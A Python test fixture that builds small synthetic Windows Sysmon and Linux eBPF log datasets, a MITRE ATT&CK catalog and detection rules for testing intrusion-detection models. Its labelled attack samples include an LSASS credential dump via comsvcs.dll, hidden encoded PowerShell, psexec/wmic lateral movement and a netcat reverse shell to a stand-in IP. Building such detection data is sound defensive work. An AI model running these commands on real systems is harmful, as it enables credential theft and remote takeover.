"""Dữ liệu đã xử lý tí hon đúng PROCESSED_DATA_CONTRACT cho test pipeline.models (không đọc data/raw)."""

from __future__ import annotations

import hashlib
import json
from pathlib import Path

import numpy as np
import pandas as pd

W_START = pd.Timestamp("2026-11-02T00:00:00Z")
L_START = pd.Timestamp("2026-11-05T00:00:00Z")
W_BENIGN = (
    ("1", "process", "chrome.exe", "explorer.exe", "chrome.exe --type=renderer --lang=en", None),
    ("3", "network", "chrome.exe", None, None, "142.250.1.1:443"),
    ("11", "file", "winword.exe", None, None, "C:\\Users\\a\\doc.docx"),
    ("13", "registry", "svchost.exe", None, None, "HKLM\\SOFTWARE\\Policies\\x"),
    ("1", "process", "svchost.exe", "services.exe", "svchost.exe -k netsvcs -p", None),
    ("22", "dns", "chrome.exe", None, None, "www.google.com"),
    ("7", "process", "svchost.exe", None, None, "C:\\Windows\\System32\\combase.dll"),
)
W_ATTACK = (
    ("1", "process", "psexec.exe", "cmd.exe", "psexec.exe \\\\h2 -u admin -p x -s cmd.exe", None, "EoRS"),
    ("1", "process", "wmic.exe", "cmd.exe", "wmic /node:h3 process call create calc.exe", None, "EoHT"),
    ("3", "network", "psexesvc.exe", None, None, "10.0.0.5:445", "EoRS"),
)
INJECTED = (
    (
        "T1003.001",
        "Credential Access",
        "10",
        "process",
        "rundll32.exe",
        "cmd.exe",
        "rundll32.exe comsvcs.dll MiniDump 624 lsass.dmp full",
        "lsass.exe",
    ),
    (
        "T1059.001",
        "Execution",
        "1",
        "process",
        "powershell.exe",
        "winword.exe",
        "powershell.exe -nop -w hidden -enc SQBFAFgA",
        None,
    ),
)
L_BENIGN = (
    ("openat", "file", "sshd", "systemd", "/etc/ssh/sshd_config", "zero"),
    ("execve", "process", "cron", "systemd", "/usr/sbin/cron", "zero"),
    ("connect", "network", "systemd-resolve", "systemd", "127.0.0.53:53", "zero"),
)
L_ATTACK = ("execve", "process", "nc", "bash", "/bin/nc -e /bin/sh 6.6.6.6 4444", "negative")


def _uid(source: str, row: int) -> str:
    return hashlib.sha256(f"synthetic|{source}|{row}".encode()).hexdigest()


def _w_events(rng: np.random.Generator, n: int) -> pd.DataFrame:
    hosts = [f"h_{i:08x}" for i in range(4)]
    offsets = np.sort(rng.uniform(0, 3 * 86400, n))
    rows = []
    for i, off in enumerate(offsets):
        attack = rng.random() < 0.15
        tpl = W_ATTACK[rng.integers(len(W_ATTACK))] if attack else (*W_BENIGN[rng.integers(len(W_BENIGN))], "Normal")
        code, cat, proc, parent, cmd, target, label_class = tpl
        rows.append(
            {
                "event_uid": _uid("W", i),
                "ts": W_START + pd.Timedelta(seconds=float(off)),
                "host_id": hosts[rng.integers(len(hosts))],
                "os_family": "windows",
                "log_channel": "sysmon",
                "event_category": cat,
                "event_code": code,
                "user": "u_0000000a",
                "process_name": proc,
                "parent_process_name": parent,
                "command_line": cmd,
                "target": target,
                "outcome": None,
                "num_args": None if cmd is None else len(cmd.split()),
                "raw_message": f"{proc} {cmd}",
                "label": int(attack),
                "label_class": label_class,
                "label_source": "original",
                "attack_technique": None,
                "attack_tactic": None,
                "source_dataset": "synthetic",
                "scenario": "T1",
                "track": "W",
                "source_file": "fixture_W",
                "row_id": i,
            }
        )
    frame = pd.DataFrame(rows)
    n_train, n_val = int(n * 0.6), int(n * 0.2)
    frame["split"] = ["train"] * n_train + ["val"] * n_val + ["test"] * (n - n_train - n_val)
    return frame


def _l_events(rng: np.random.Generator, n: int) -> pd.DataFrame:
    hosts = [f"h_1{i:07x}" for i in range(6)]
    rows = []
    for i in range(n):
        host_idx = i % 6
        split = "train" if host_idx < 3 else ("val" if host_idx == 3 else "test")
        evil = split == "test" and rng.random() < 0.2
        code, cat, proc, parent, args, outcome = L_ATTACK if evil else L_BENIGN[rng.integers(len(L_BENIGN))]
        rows.append(
            {
                "event_uid": _uid("L", i),
                "ts": L_START + pd.Timedelta(seconds=float(i * 7)),
                "host_id": hosts[host_idx],
                "os_family": "linux",
                "log_channel": "ebpf",
                "event_category": cat,
                "event_code": code,
                "user": "u_000000ff",
                "process_name": proc,
                "parent_process_name": parent,
                "command_line": args,
                "target": args.split()[-1],
                "outcome": outcome,
                "num_args": len(args.split()),
                "raw_message": args,
                "label": int(evil),
                "label_class": "evil" if evil else "benign",
                "label_source": "original",
                "attack_technique": None,
                "attack_tactic": None,
                "source_dataset": "synthetic",
                "split": split,
                "scenario": "T2",
                "track": "L",
                "beth_pid_le2": False,
                "beth_ppid_le2": evil,
                "beth_uid_lt1000": not evil,
                "beth_mnt_host": True,
                "source_file": "fixture_L",
                "row_id": i,
            }
        )
    return pd.DataFrame(rows)


def _injected(rng: np.random.Generator, test: pd.DataFrame) -> pd.DataFrame:
    rows = []
    ts0, ts1 = test["ts"].min(), test["ts"].max()
    for i in range(24):
        technique, tactic, code, cat, proc, parent, cmd, target = INJECTED[i % len(INJECTED)]
        rows.append(
            {
                "event_uid": _uid("inj", i),
                "ts": ts0 + (ts1 - ts0) * float(rng.random()),
                "host_id": test["host_id"].iloc[i % len(test)],
                "os_family": "windows",
                "log_channel": "sysmon",
                "event_category": cat,
                "event_code": code,
                "user": "u_0000000a",
                "process_name": proc,
                "parent_process_name": parent,
                "command_line": cmd,
                "target": target,
                "outcome": None,
                "num_args": len(cmd.split()),
                "raw_message": cmd,
                "label": 1,
                "label_class": technique,
                "label_source": "injected",
                "attack_technique": technique,
                "attack_tactic": tactic,
                "source_dataset": "synthetic",
                "split": "test",
                "scenario": "T3",
                "track": "W",
                "source_file": "fixture_inj",
                "row_id": i,
            }
        )
    return pd.DataFrame(rows)


def _typed(frame: pd.DataFrame) -> pd.DataFrame:
    out = frame.copy()
    out["ts"] = pd.to_datetime(out["ts"], utc=True).astype("datetime64[ms, UTC]")
    out["label"] = out["label"].astype("int8")
    out["num_args"] = pd.array(out["num_args"], dtype="Int32")
    return out


def write_fixture(out_dir: Path, seed: int = 7, n_w: int = 1500, n_l: int = 900) -> Path:
    rng = np.random.default_rng(seed)
    out_dir.mkdir(parents=True, exist_ok=True)
    w = _w_events(rng, n_w)
    _typed(w).to_parquet(out_dir / "track_W.parquet", compression="zstd", index=False)
    _typed(_l_events(rng, n_l)).to_parquet(out_dir / "track_L.parquet", compression="zstd", index=False)
    _typed(_injected(rng, w[w["split"] == "test"])).to_parquet(out_dir / "injected_T3.parquet", index=False)
    bench = out_dir / "bench"
    bench.mkdir(exist_ok=True)
    catalog = [
        {
            "technique_id": t,
            "name": n,
            "tactic": tac,
            "url": f"https://attack.mitre.org/techniques/{t.replace('.', '/')}/",
        }
        for t, n, tac in (
            ("T1003.001", "LSASS Memory", "Credential Access"),
            ("T1059.001", "PowerShell", "Execution"),
            ("T1210", "Exploitation of Remote Services", "Lateral Movement"),
            ("T1550.002", "Pass the Hash", "Lateral Movement"),
            ("T1550.003", "Pass the Ticket", "Lateral Movement"),
        )
    ]
    (bench / "attack_catalog.json").write_text(json.dumps(catalog), encoding="utf-8")
    return out_dir


RULES_YAML = """
version: 1
rules:
  - id: lsass_access
    technique_id: T1003.001
    match:
      event_code: ["10"]
      target_contains: ["lsass.exe"]
  - id: encoded_powershell
    technique_id: T1059.001
    match:
      process_name: ["powershell.exe"]
      command_line_regex: "-enc(odedcommand)?\\\\s"
  - id: unapproved
    technique_id: T1003.001
    approved: false
    match:
      process_name: ["chrome.exe"]
"""


def write_config(
    path: Path, data_dir: Path, work_dir: Path, rules_path: Path, seeds: tuple[int, ...] = (13, 42)
) -> Path:
    rules_path.write_text(RULES_YAML, encoding="utf-8")
    cfg = {
        "data_dir": data_dir.as_posix(),
        "work_dir": work_dir.as_posix(),
        "seeds": list(seeds),
        "online_seed": 42,
        "synthetic": True,
        "git_commit": "test000",
        "features": {"tfidf_max_features": 40, "top_event_codes": 10, "beth_flags": False},
        "models": {
            "iforest": {"n_estimators": 30, "max_samples": 128},
            "rf": {"n_estimators": 20},
            "xgb": {"n_estimators": 20, "max_depth": 3},
            "deeplog": {"max_epochs": 1, "hidden": 16, "embedding": 8, "batch_size": 256},
            "lstm_sup": {"max_epochs": 1, "hidden": 8, "embedding": 8, "batch_size": 128, "window": 50},
        },
        "xai": {"attack_rules": rules_path.as_posix(), "llm_top_alerts": 5},
    }
    import yaml

    path.write_text(yaml.safe_dump(cfg), encoding="utf-8")
    return path
